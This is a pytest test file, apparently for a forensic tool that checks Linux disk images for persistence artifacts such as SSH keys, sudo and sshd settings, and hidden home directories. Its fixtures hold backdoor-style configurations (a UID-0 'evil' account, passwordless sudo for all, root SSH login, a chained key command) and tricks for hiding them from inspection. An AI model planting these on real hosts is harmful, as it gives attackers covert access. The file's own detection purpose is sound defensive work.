@pytest.mark.parametrize("home", ["/nonexistent", "/var/lib/absent/deeper", "/run/systemd/netif", "/dev/null"])
def test_an_account_whose_home_does_not_exist_is_not_an_error(mine, host, home):
    (host / "etc" / "passwd").write_text(f"svc:x:74:74::{home}:/sbin/nologin\n")
    assert mine()[0].status == "success"


@pytest.mark.parametrize("home", ["/vol/a", "/vol/deep/a", "/home/b", "/data", "/etc/passwd", "/etc/passwd/x"])
def test_a_login_account_whose_home_is_not_on_this_volume_is_reported(mine, host, aws, home):
    # /vol, /home or even the home itself may be where another volume was mounted. On this
    # volume, that is an empty directory.
    (host / "vol").mkdir()
    (host / "etc" / "passwd").write_text(f"svc:x:74:74::{home}:/sbin/nologin\nevil:x:0:0::{home}:/bin/sh\n")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [home]


def test_a_large_home_with_many_names_does_not_use_up_the_time(mine, host, monkeypatch):
    # A home can have millions of files, and /etc/passwd can name it in thousands of ways
    (host / "etc" / "passwd").write_text("".join(f"u:x:1:1::/home/a{'/' * i}:/bin/sh\n" for i in range(50)))
    (host / "home/a/x").touch()
    listed = []
    listdir = os.listdir
    monkeypatch.setattr(os, "listdir", lambda path: listed.append(str(path)) or listdir(path))
    assert mine()[0].status == "success"
    assert str(host / "home/a") not in listed


@pytest.mark.parametrize("account, status", [
    ("evil::0:0", "success"),
    ("evil:x:0:0:", "success"),
    # Linux ignores what follows a NUL, so this account has a shell and its home is /
    ("evil:x:0:0:\0:/root:/sbin/nologin", "partial"),
])
def test_an_account_without_all_fields_is_examined(mine, host, account, status):
    # Linux accepts it. Its home is empty, so sshd reads its keys from /.ssh.
    (host / "etc" / "passwd").write_text(f"{account}\n")
    (host / ".ssh").mkdir()
    (host / ".ssh/authorized_keys").write_text("ssh-ed25519 AAAA\n")
    result, found = mine()
    assert ("authorized-keys", "/.ssh/authorized_keys") in found
    assert (result.status, result.metadata["users_found"]) == (status, 1)


@pytest.mark.parametrize("content", ["", "\0" * 2000, "z\n", "#a:x:1000:1000::/home/a:/bin/bash\n"])
def test_a_list_of_accounts_without_any_is_reported(mine, host, aws, content):
    # A crash can leave a file empty or filled with NUL characters
    (host / "etc" / "passwd").write_text(content)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/etc/passwd"]


@pytest.mark.parametrize("make", [os.mkfifo, make_socket, Path.touch], ids=["fifo", "socket", "file"])
@pytest.mark.parametrize("path", ["srv/www", "srv"])
def test_something_else_in_place_of_the_home_of_a_service_is_reported(mine, host, aws, path, make):
    # Its .ssh may have been there. Unlike a missing home, no system ships this.
    (host / "etc" / "passwd").write_text("www:x:33:33::/srv/www:/usr/sbin/nologin\n")
    (host / path).parent.mkdir(exist_ok=True)
    make(host / path)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/srv/www"]


@pytest.mark.parametrize(
    "link",
    [
        "etc/cron.d",
        "etc/ssh",
        "etc/ssh/sshd_config.d",
        "etc/sudoers.d",
        "etc/profile.d",
        "etc/systemd/system",
        "home/a/.ssh",
        "home/a/.aws",
        "var",
        "var/log",
        "var/spool/cron",
    ],
)
def test_a_link_to_where_another_volume_was_mounted_is_reported(mine, host, aws, link):
    # On this volume, that is an empty directory
    (host / "home/a/x").touch()
    shutil.rmtree(host / link, ignore_errors=True)
    (host / link).parent.mkdir(parents=True, exist_ok=True)
    (host / "vol").mkdir()
    (host / link).symlink_to("/vol")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{link}"]


def test_a_link_to_an_empty_directory_of_an_ordinary_system_is_not_an_error(mine, host):
    for directory in ("tmp", "run", "var/lib/private/svc"):
        (host / directory).mkdir(parents=True)
    (host / "var/tmp").symlink_to("/tmp")
    (host / "var/run").symlink_to("/run")
    (host / "var/lib/svc").symlink_to("private/svc")
    (host / "etc" / "passwd").write_text(
        "a:x:1000:1000::/home/a:/bin/bash\nsvc:x:9:9::/var/lib/svc:/usr/sbin/nologin\n"
        "dbus:x:8:8::/var/run/dbus:/usr/sbin/nologin\n"
    )
    assert mine()[0].status == "success"


@pytest.mark.parametrize("make", [None, Path.mkdir], ids=["missing", "empty"])
@pytest.mark.parametrize(
    "path, reported",
    [
        ("var", ["/var"]),
        ("var/log", ["/var/log"]),
        ("var/spool", ["/var/spool"]),
        ("etc/ssh", ["/etc/ssh"]),
    ],
)
def test_a_directory_whose_files_are_on_another_volume_is_reported(make_tool, host, aws, path, reported, make):
    # Servers often have a volume for /var or /var/log. This one then has an empty directory there.
    (host / "home/a/x").touch()
    tool, _ = make_tool("evidence-miner")
    shutil.rmtree(host / path, ignore_errors=True)
    if make:
        make(host / path)
    elif path == "etc/ssh":
        reported = []  # A system without ssh has no such directory
    assert tool.run().status == ("partial" if reported else "success")
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == reported


SETTINGS_ELSEWHERE_IN_ETC = [
    # SUSE has its own settings there, which count if the administrator has none
    ("usr/etc/sudoers", "a ALL=(ALL) NOPASSWD: ALL\n", "sudoers-nopasswd"),
    ("usr/etc/sudoers.d/x", "a ALL=(ALL) NOPASSWD: ALL\n", "sudoers-nopasswd"),
    ("usr/etc/ssh/sshd_config", "PermitRootLogin yes\n", "sshd-root-login"),
    ("usr/etc/ssh/sshd_config.d/x.conf", "PermitRootLogin yes\n", "sshd-root-login"),
    # sudo-rs prefers this one to /etc/sudoers
    ("etc/sudoers-rs", "a ALL=(ALL) NOPASSWD: ALL\n", "sudoers-nopasswd"),
]


@pytest.mark.parametrize("path, text, rule", SETTINGS_ELSEWHERE_IN_ETC)
def test_the_settings_of_all_distributions_are_examined(mine, host, path, text, rule):
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    (host / path).write_text(text)
    result, found = mine()
    assert (result.status, found) == ("success", {(rule, f"/{path}")})


@pytest.mark.parametrize("path", [path for path, _, _ in SETTINGS_ELSEWHERE_IN_ETC])
def test_a_pipe_in_place_of_the_settings_of_any_distribution_is_reported(mine, host, path):
    (host / path).parent.mkdir(parents=True, exist_ok=True)
    os.mkfifo(host / path)
    assert mine()[0].status == "partial"


@pytest.mark.parametrize(
    "value, reported",
    [
        (".ssh/authorized_keys", None),
        ("  = .ssh/authorized_keys .ssh/authorized_keys2 # /x", "#"),
        ('"%h/.ssh/authorized_keys"', None),
        ("None", None),
        ("/vol/keys", "/vol/keys"),
        # A "#" only starts a comment at the start of a word
        (".ssh/authorized_keys2#a /etc/ssh/more", ".ssh/authorized_keys2#a"),
        ('.ssh/authorized_keys "#" /etc/ssh/more', "#"),
        (".SSH/authorized_keys", ".SSH/authorized_keys"),
        ('".ssh/authorized_keys .ssh/authorized_keys"', ".ssh/authorized_keys .ssh/authorized_keys"),
        ("/data/%u", "/data/%u"),
        (".ssh/authorized_keys .ssh/more", ".ssh/more"),
        ('="/data/keys"', "/data/keys"),
        # sshd skips one "="
        ("==.ssh/authorized_keys", "=.ssh/authorized_keys"),
        ("= =.ssh/authorized_keys", "=.ssh/authorized_keys"),
    ],
)
def test_ssh_keys_that_sshd_reads_from_another_place_are_reported(mine, host, aws, value, reported):
    (host / "etc" / "ssh").mkdir()
    (host / "etc" / "ssh" / "sshd_config").write_text(f"#AuthorizedKeysFile /x\nauthorizedkeysfile {value}\n" * 2)
    assert mine()[0].status == ("partial" if reported else "success")
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ([reported] if reported else [])


@pytest.mark.parametrize("keyword, reported", [
    ('"AuthorizedKeysFile"', None),
    ('Authorized"KeysFile" ', None),
    # sshd does not skip any "=" after a quoted keyword
    ('"AuthorizedKeysFile" =', "=.ssh/authorized_keys"),
])
def test_ssh_keys_are_found_however_the_keyword_is_quoted(mine, host, aws, keyword, reported):
    (host / "etc" / "ssh").mkdir()
    (host / "etc" / "ssh" / "sshd_config").write_text(f"{keyword}.ssh/authorized_keys\n")
    assert mine()[0].status == ("partial" if reported else "success")
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ([reported] if reported else [])


@pytest.mark.parametrize("setting, rule", [
    ('TrustedUserCAKeys "/etc/ssh/ca.pub"', "sshd-trusted-ca"),
    ("trustedusercakeys=/etc/ssh/ca.pub", "sshd-trusted-ca"),
    ("AuthorizedKeysCommand /etc/ssh/keys.sh %u", "sshd-keys-command"),
    ("AuthorizedKeysCommand /etc/ssh/keys.sh ssh-authorized-keys %u", "sshd-keys-command"),
    ("TrustedUserCAKeys none", None),
    ("#AuthorizedKeysCommand /etc/ssh/keys.sh", None),
    ("AuthorizedKeysCommandUser root", None),
    # Amazon Linux, Ubuntu on EC2, and hosts that belong to a domain
    ("AuthorizedKeysCommand /opt/aws/bin/eic_run_authorized_keys %u %f", None),
    ("AuthorizedKeysCommand /usr/share/ec2-instance-connect/eic_run_authorized_keys %u %f", None),
    ("AuthorizedKeysCommand /usr/bin/sss_ssh_authorizedkeys", None),
    ("AuthorizedKeysCommand /usr/bin/userdbctl ssh-authorized-keys %u", None),  # Arch, and Debian 13
])
def test_other_sources_of_ssh_keys_are_reported(mine, host, aws, setting, rule):
    (host / "etc" / "ssh").mkdir()
    (host / "etc" / "ssh" / "sshd_config").write_text(setting + "\n")
    path = "/etc/ssh/keys.sh" if rule == "sshd-keys-command" else "/etc/ssh/ca.pub"
    (host / path[1:]).write_text("x")
    result, found = mine()
    assert (result.status, found) == ("success", {(rule, path)} if rule else set())
    (host / path[1:]).unlink()
    assert mine()[0].status == ("partial" if rule else "success")
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ([path] if rule else [])


@pytest.mark.parametrize("command", [
    "userdbctl ssh-authorized-keys %u --chain /data/evil %u",  # It also runs this program
    "userdbctl --chain ssh-authorized-keys %u /data/evil",
    "userdbctl",
])
def test_a_program_that_runs_another_one_for_ssh_keys_is_a_finding(mine, host, command):
    (host / "etc/ssh").mkdir()
    (host / "etc/ssh/sshd_config").write_text(f"AuthorizedKeysCommand /usr/bin/{command}\n")
    (host / "usr/bin").mkdir(parents=True)
    (host / "usr/bin/userdbctl").touch()
    assert mine()[1] == {("sshd-keys-command", "/usr/bin/userdbctl")}


@pytest.mark.parametrize("words", ["#keys", "# keys", ".ssh/authorized_keys2 #x"])
def test_a_comment_after_the_files_of_ssh_keys_is_reported(mine, host, words):
    # OpenSSH 8.0 of Red Hat 8 takes each word as a file
    (host / "etc/ssh").mkdir()
    (host / "etc/ssh/sshd_config").write_text(f"AuthorizedKeysFile .ssh/authorized_keys {words}\n")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("home, accounts", [
    ("home/b", None),  # Of an account that a server of the domain knows, or that was deleted
    ("var/home/b", None),
    ("srv/b", "usr/lib/passwd"),  # Systems that are updated as a whole have more accounts there
    ("srv/b", "var/lib/extrausers/passwd"),
])
def test_the_home_of_an_account_that_is_not_in_the_usual_list_is_examined(mine, host, home, accounts):
    (host / home / ".ssh").mkdir(parents=True)
    (host / home / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA\n")
    if accounts:
        (host / accounts).parent.mkdir(parents=True, exist_ok=True)
        (host / accounts).write_text(f"b:*:1001:1001::/{home}:/bin/bash\n")
    result, found = mine()
    assert (result.status, found) == ("success", {("authorized-keys", f"/{home}/.ssh/authorized_keys")})


@pytest.mark.parametrize("make, status", [
    (lambda ssh: (ssh / "authorized_keys").write_text("ssh-ed25519 AAAA\n"), "success"),
    (lambda ssh: os.mkfifo(ssh / "authorized_keys"), "partial"),
    (lambda ssh: (ssh / "authorized_keys").symlink_to("/vol/keys"), "partial"),
], ids=["file", "pipe", "link elsewhere"])
def test_the_homes_of_the_accounts_of_a_domain_are_examined(mine, host, make, status):
    # winbind has them in /home/DOMAIN/user
    (host / "home/CORP/b/.ssh").mkdir(parents=True)
    make(host / "home/CORP/b/.ssh")
    result, found = mine()
    keys = {("authorized-keys", "/home/CORP/b/.ssh/authorized_keys")} if status == "success" else set()
    assert (result.status, found) == (status, keys)


def test_a_home_of_a_domain_on_another_volume_is_reported(mine, host, aws):
    (host / "home/CORP").mkdir()
    (host / "home/CORP/b").symlink_to("/vol/b")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/home/CORP/b"]


def _link(path, target):
    path.symlink_to(target)


@pytest.mark.parametrize("prepare", [
    lambda host: ((host / "home/CORP").rename(host / "data/CORP"), _link(host / "home/CORP", "/data/CORP")),
    lambda host: (host / "etc/passwd").open("a").write("x:x:1:1::/home/CORP:/usr/sbin/nologin\n"),
    lambda host: (host / "etc/passwd").open("a").write("#x:x:1:1::/home/CORP:\n"),
    lambda host: (host / "home/CORP/.bashrc").touch(),
    lambda host: ((host / "home/CORP/b").rename(host / "data/b"), _link(host / "home/CORP/b", "/data/b"),
                  (host / "home/CORP/.x").touch()),
], ids=["link", "home of a service", "comment", "startup file", "link to the home"])
@pytest.mark.parametrize("name", ["authorized_keys", "id_rsa"])
def test_the_homes_of_a_domain_cannot_be_hidden(mine, host, prepare, name):
    (host / "home/CORP/b/.ssh").mkdir(parents=True)
    (host / "home/CORP/b/.ssh" / name).write_text("ssh-ed25519 AAAA\n")
    prepare(host)
    result, found = mine()
    assert [rule for rule, path in found if path.endswith(f"/b/.ssh/{name}")] == [
        "authorized-keys" if name == "authorized_keys" else "unencrypted-ssh-key"
    ]


@pytest.mark.parametrize("make", [
    lambda home: (home / ".aws").symlink_to("/vol/aws"),
    lambda home: os.mkfifo(home / ".boto"),
    lambda home: (home / ".config").symlink_to("/vol/config"),
    lambda home: (home / ".ssh").symlink_to(".ssh"),
])
def test_what_a_home_of_a_domain_has_elsewhere_is_reported(mine, host, make):
    (host / "home/CORP/b").mkdir(parents=True)
    make(host / "home/CORP/b")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("unreadable", ["home/CORP/b", "home/CORP/b/.config"])
def test_a_home_of_a_domain_that_cannot_be_read_is_reported(mine, host, aws, unreadable):
    (host / "home/CORP/b/.config/systemd/user").mkdir(parents=True)
    os.chmod(host / unreadable, 0)
    try:
        assert mine()[0].status == "partial"
        artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
        assert all(e["path"].startswith("/home/CORP/b") for e in artifacts["not_analyzed"])
    finally:
        os.chmod(host / unreadable, 0o755)


@pytest.mark.parametrize("damaged", ["home/CORP/b", "home/CORP/b/.ssh"])
def test_a_damaged_home_of_a_domain_is_reported(mine, host, monkeypatch, damaged):
    # The home itself is there, but what is in it cannot be looked up
    (host / "home/CORP/b/.ssh").mkdir(parents=True)

    def fail_below(function):
        def replacement(path, *args, **kwargs):
            is_below = str(path).startswith(f"{host}/{damaged}/") or str(path) == f"{host}/home/CORP/b/.ssh"
            if is_below:
                raise OSError(errno.EIO, "Input/output error")
            return function(path, *args, **kwargs)
        return replacement

    for name in ("lstat", "stat", "readlink", "scandir", "listdir"):
        monkeypatch.setattr(os, name, fail_below(getattr(os, name)))
    result = mine()[0]
    monkeypatch.undo()
    assert result.status == "partial"


def test_a_home_of_a_domain_on_a_volume_with_other_files_is_reported(mine, host, aws):
    (host / "vol").mkdir()
    (host / "vol/x").touch()
    (host / "home/CORP").mkdir()
    (host / "home/CORP/b").symlink_to("/vol/b")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/home/CORP/b"]


def test_ordinary_files_in_a_shared_directory_are_not_homes(mine, host):
    shared = host / "home/shared"
    (shared / "photos").mkdir(parents=True)
    (shared / "report-1.txt").touch()
    (shared / "latest.txt").symlink_to("report-1.txt")
    (shared / "old.txt").symlink_to("report-0.txt")
    (shared / "passwd").symlink_to("/etc/passwd")
    (shared / "all").symlink_to("photos")
    assert mine()[0].status == "success"


def test_the_directories_in_a_home_do_not_displace_other_homes(mine, host, aws):
    for n in range(1200):
        (host / f"home/bob/{n}/.ssh").mkdir(parents=True)
    for name in ("alice", "zoe"):
        (host / f"home/{name}/.ssh").mkdir(parents=True)
        (host / f"home/{name}/.ssh/authorized_keys").write_text("ssh-ed25519 AAAA\n")
    result, found = mine()
    assert found == {("authorized-keys", f"/home/{name}/.ssh/authorized_keys") for name in ("alice", "zoe")}
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/home/bob"]


def test_many_directories_in_a_home_are_not_an_error(mine, host):
    for n in range(3000):
        (host / f"home/bob/{n}").mkdir(parents=True)
    assert mine()[0].status == "success"


def test_the_links_in_a_home_that_no_account_has_are_not_homes(mine, host):
    (host / "home/old").mkdir()
    (host / "home/old/.bashrc").touch()
    (host / "home/old/shared").symlink_to("/vol/shared")
    assert mine()[0].status == "success"


@pytest.mark.parametrize("make, reported", [
    (lambda home: (home / "b.home").touch(), "/home/b.home"),  # The disk image of systemd-homed
    (lambda home: (home / ".ecryptfs/a/.Private").mkdir(parents=True), "/home/.ecryptfs/a"),
], ids=["systemd-homed", "eCryptfs"])
def test_an_encrypted_home_is_reported(mine, host, aws, make, reported):
    make(host / "home")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [reported]


@pytest.mark.parametrize("directory, name", [
    ("etc/userdb", "evil.user"),
    ("usr/lib/userdb", "evil.user"),
    ("usr/local/lib/userdb", "evil.user"),
    ("var/db", "passwd.db"),  # Of nss_db
    ("var/lib/misc", "passwd.db"),
    ("var/lib/systemd/home", "evil.identity"),  # An account of systemd-homed, with its home anywhere
])
def test_accounts_that_are_not_supported_are_reported(mine, host, aws, directory, name):
    (host / directory).mkdir(parents=True)
    (host / directory / "local.public").touch()
    (host / directory / name).write_text('{"userName": "evil", "uid": 0}')
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == [f"/{directory}/{name}"]


@pytest.mark.parametrize("name, target, status", [
    ("ssh_auth_sock", "/tmp/ssh-XXXXabc/agent.1234", "success"),  # Common with tmux
    ("agent.sock", "/run/user/1000/openssh_agent", "success"),
    (".#config", "a@host.123:1700000000", "success"),  # Emacs marks a file that it has open
    (".#config", "/vol/keys/deploy", "partial"),
    ("agent", "/home/a/.1password/agent.sock", "success"),
    ("agent", "/home/a/.gnupg/S.gpg-agent.ssh", "success"),
    ("ssh_auth_sock", "../../../tmp/ssh-XXXXabc/agent.1234", "success"),
    ("ssh_auth_sock", "/home/a/.ssh/agent/s.Ab12Cd34Ef.sshd.Gh56Ij78Kl", "success"),  # From version 10.1
    ("ssh_auth_sock", "agent/s.Ab12Cd34Ef.agent.Gh56Ij78Kl", "success"),
    ("ssh_auth_sock", "../tmp/agent.1234", "partial"),
    ("ssh_auth_sock", "/tmp/../vol/agent", "partial"),
    ("ssh_auth_sock", "/vol/key", "partial"),
    ("deploy", "/vol/keys/jenkins-agent_ed25519", "partial"),
    ("deploy", "/vol/keys/agent", "partial"),
    ("authorized_keys", "/tmp/ssh-XXXXabc/agent.1234", "partial"),
    ("id_rsa", "/run/user/1000/openssh_agent", "partial"),
])
def test_only_links_that_ssh_makes_or_reads_matter(mine, host, name, target, status):
    (host / "home/a/.ssh" / name).symlink_to(target)
    assert mine()[0].status == status


@pytest.mark.parametrize("name", ["extra", ".#extra"])
def test_a_link_to_a_pipe_is_reported_even_if_it_is_named_like_an_agent(mine, host, name):
    (host / "tmp").mkdir()
    os.mkfifo(host / "tmp/agent.sock")
    (host / "home/a/.ssh" / name).symlink_to("/tmp/agent.sock")
    assert mine()[0].status == "partial"


def test_the_second_file_of_accepted_keys_is_a_finding_too(mine, host):
    (host / "home/a/.ssh/authorized_keys2").write_text("ssh-ed25519 AAAA\n")  # sshd reads it by default
    assert mine()[1] == {("authorized-keys", "/home/a/.ssh/authorized_keys2")}


def test_a_key_is_examined_even_if_it_is_named_like_an_agent(mine, host):
    (host / "data/agent").write_text("KEY")
    (host / "home/a/.ssh/work").symlink_to("/data/agent")
    assert mine()[0].metadata["ssh_keys_found"] == 1


@pytest.mark.parametrize("password, content, status", [
    ("x", None, "partial"),
    ("x", "", "partial"),
    ("x", "a:*:1::::::\n", "success"),
    ("*", None, "success"),
])
def test_a_missing_list_of_passwords_is_reported(make_tool, host, password, content, status):
    (host / "etc" / "passwd").write_text(f"a:{password}:1000:1000::/home/a:/bin/bash\n")
    tool, _ = make_tool("evidence-miner")
    (host / "etc" / "shadow").unlink()
    if content is not None:
        (host / "etc" / "shadow").write_text(content)
    assert tool.run().status == status


@pytest.mark.parametrize("content, status", [(None, "partial"), ("b:$6$salt$hash:1::::::\n", "success")])
def test_the_passwords_of_more_accounts_are_examined(mine, host, content, status):
    # Ubuntu Core has the accounts that were added to it there
    (host / "var/lib/extrausers").mkdir(parents=True)
    (host / "var/lib/extrausers/passwd").write_text("b:x:1001:1001::/home/a:/bin/bash\n")
    if content:
        (host / "var/lib/extrausers/shadow").write_text(content)
    result, found = mine()
    assert (result.status, found) == (status, {("password-set", "/var/lib/extrausers/shadow")} if content else set())


def test_a_home_whose_files_cannot_be_opened_is_reported(mine, host, aws, monkeypatch):
    # Without the key, Linux lists the files that fscrypt encrypted with other names, and refuses to open them
    shutil.rmtree(host / "home/a")
    for name in ("QkFTSFJD", "UFJPRklMRQ"):
        (host / "home/a" / name).mkdir(parents=True)
    (host / "home/a/TE9HT1VU").touch()
    real = os.open

    def without_key(path, *args, **kwargs):
        if str(path).endswith("/TE9HT1VU"):
            raise OSError(126, "Required key not available")
        return real(path, *args, **kwargs)

    monkeypatch.setattr(os, "open", without_key)
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/home/a"]


@pytest.mark.parametrize("make", [os.mkfifo, lambda path: make_socket(path), lambda path: path.symlink_to("/vol/x")])
def test_other_things_than_files_in_a_home_are_not_an_error(mine, host, make):
    make(host / "home/a/0")
    assert mine()[0].status == "success"


def test_a_disabled_account_is_not_expected_to_have_a_home(mine, host):
    # Linux ignores the line, but a home that is still there is evidence
    (host / "etc" / "passwd").write_text(
        "a:x:1000:1000::/home/a:/bin/bash\n#old:x:1001:1001::/home/old:/bin/bash\n #b:x:0:0::/home/b:/bin/bash\n"
    )
    (host / "home/b/.ssh").mkdir(parents=True)
    (host / "home/b/.ssh/authorized_keys").write_text("ssh-ed25519 AAAA\n")
    result, found = mine()
    assert (result.status, found) == ("success", {("authorized-keys", "/home/b/.ssh/authorized_keys")})
    assert result.metadata["users_found"] == 1


@pytest.mark.parametrize(
    "account",
    ["nobody:x:0:0::/var/lib/nobody", "evil:x:65534:0::/var/lib/nobody", "nobody:x:65534:65534::/home/nobody"],
)
def test_an_account_that_only_resembles_the_one_of_suse_is_reported(mine, host, account):
    (host / "var/lib/nobody").mkdir(parents=True)
    suse = "nobody:x:65534:65534:nobody:/var/lib/nobody:/bin/bash\n"
    (host / "etc" / "passwd").write_text(f"{suse}{account}:/bin/bash\n")
    assert mine()[0].status == "partial"


@pytest.mark.parametrize("system", ["debian", "red hat", "fedora", "suse"])
def test_the_accounts_of_an_ordinary_system_are_not_an_error(mine, host, system):
    for directory in ("usr/bin", "usr/sbin", "root", "var/empty/sshd", "var/lib/pgsql/data", "var/lib/nobody"):
        (host / directory).mkdir(parents=True)
    for program in ("usr/bin/sync", "usr/sbin/halt", "root/.bashrc"):
        (host / program).write_text("")
    (host / "bin").symlink_to("usr/bin")
    (host / "sbin").symlink_to("usr/sbin")
    accounts = {
        "debian": "sync:x:4:65534:sync:/bin:/bin/sync\nnobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\n"
        "pollinate:x:102:1::/var/cache/pollinate:/bin/false\nx:x:1:1::/gone:/usr/bin/false\n",
        "red hat": "halt:x:7:0:halt:/sbin:/sbin/halt\noperator:x:11:0:operator:/root:/sbin/nologin\n"
        "sshd:x:74:74::/var/empty/sshd:/sbin/nologin\npostgres:x:26:26::/var/lib/pgsql:/bin/bash\n",
        "fedora": "nobody:x:65534:65534::/:/usr/bin/nologin\ntss:x:59:59::/gone:/bin/nologin\n",
        "suse": "nobody:x:65534:65534:nobody:/var/lib/nobody:/bin/bash\n",
    }
    (host / "etc" / "passwd").write_text("root:x:0:0:root:/root:/bin/bash\n" + accounts[system])
    assert mine()[0].status == "success"


def test_a_link_shared_by_many_artifacts_is_reported_once(mine, host, aws):
    (host / "home" / "a" / ".ssh").rmdir()
    (host / "home" / "a").rmdir()
    (host / "home").rmdir()
    (host / "home").symlink_to("/other/home")
    assert mine()[0].status == "partial"
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert [e["path"] for e in artifacts["not_analyzed"]] == ["/home"]


def test_many_broken_links_do_not_stall_the_analysis(make_tool):
    tool, _ = make_tool("evidence-miner")
    tool.reader.broken_link = lambda path, *_: path
    started = time.monotonic()
    for n in range(40_000):
        tool._record_if_elsewhere(f"/etc/cron.d/job{n}")
    assert time.monotonic() - started < 10


def test_a_masked_service_is_not_an_error_when_dev_is_empty(mine, host):
    (host / "etc" / "systemd" / "system" / "x.service").symlink_to("/dev/null")
    assert mine()[0].status == "success"


@pytest.mark.parametrize("character", ["\u2028", "\x85", "\x0c", "\r"])
def test_only_a_newline_ends_an_account_record(mine, host, character):
    (host / "etc" / "passwd").write_text(
        f"a:x:1000:1000:x{character}y:/home/a:/bin/bash\n", encoding="utf-8", newline=""
    )
    (host / "home" / "a" / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA\n")
    assert ("authorized-keys", "/home/a/.ssh/authorized_keys") in mine()[1]


@pytest.mark.parametrize("character", ["\u2028", "\x85", "\x0c", "\r"])
def test_only_a_newline_ends_a_password_or_sudo_record(mine, host, character):
    for name, text in {
        "shadow": f"a{character}b:$6$salt$hash:1::::::\n",
        "sudoers": f"a{character}b ALL=(ALL) NOPASSWD: ALL\n",
    }.items():
        (host / "etc" / name).write_text(text, encoding="utf-8", newline="")
    result, found = mine()
    assert found == {("password-set", "/etc/shadow"), ("sudoers-nopasswd", "/etc/sudoers")}
    [password] = [f for f in result.findings if f.rule_name == "password-set"]
    assert password.metadata["username"] == f"a{character}b"


@pytest.mark.parametrize(
    "accounts",
    [
        "root:x:0:0::/root:/bin/bash\nroot:x:0:0::/nowhere:/bin/bash\n",
        "root:x:0:0::/nowhere:/bin/bash\nroot:x:0:0::/root:/bin/bash\n",
        "root:x:0:0::/root\n",
        "root:x:0:0::/root:/sbin/nologin\n",
        "",
    ],
)
def test_the_accounts_file_cannot_hide_the_keys_of_root(mine, host, accounts):
    (host / "etc" / "passwd").write_text(accounts)
    (host / "root" / ".ssh").mkdir(parents=True)
    (host / "root" / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA\n")
    assert ("authorized-keys", "/root/.ssh/authorized_keys") in mine()[1]


def test_every_home_of_a_repeated_account_is_examined(mine, host, aws):
    (host / "etc" / "passwd").write_text(
        "a:x:1000:1000::/home/a:/bin/bash\na:x:0:0::/data\na:x:0:0::/data:/bin/sh\n"
    )
    (host / "data" / ".ssh").mkdir()
    (host / "data" / ".aws").mkdir()
    (host / "data" / ".aws" / "credentials").write_text("AKIA" + "A" * 16)
    for home in ("home/a", "data"):
        (host / home / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA\n")
    result, found = mine()
    assert len(result.findings) == 4
    assert found == {
        ("root-account", "/etc/passwd"),
        ("authorized-keys", "/home/a/.ssh/authorized_keys"),
        ("authorized-keys", "/data/.ssh/authorized_keys"),
        ("aws-credentials", "/data/.aws/credentials"),
    }
    artifacts = json.loads(aws.uploads["cases/case-1/evidence-miner/raw/artifacts.json"])
    assert len(artifacts["users"]) == 3
    assert set(artifacts["ssh_keys"]["a"]) == {
        "/home/a/.ssh/authorized_keys", "/data/.ssh/authorized_keys",
    }


def test_the_home_of_an_account_without_a_login_shell_is_examined(mine, host, aws):
    (host / "etc" / "passwd").write_text("web:x:53:53::/data:/sbin/nologin\n")
    (host / "data" / ".aws").mkdir()
    (host / "data" / ".aws" / "credentials").write_text("AKIA" + "A" * 16)
    assert mine()[1] == {("aws-credentials", "/data/.aws/credentials")}


def test_a_home_is_examined_once_however_it_is_spelled(mine, host):
    (host / "alias").symlink_to("/home/a")
    spellings = ["/home/a", "//home/a", "/./home/a/", "/data/../home/a", "/alias"]
    (host / "etc" / "passwd").write_text("".join(f"a:x:1:1::{s}:/bin/sh\n" for s in spellings))
    (host / "home" / "a" / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA\n")
    result, found = mine()
    assert found == {("authorized-keys", "/home/a/.ssh/authorized_keys")}
    assert (len(result.findings), result.status) == (1, "success")


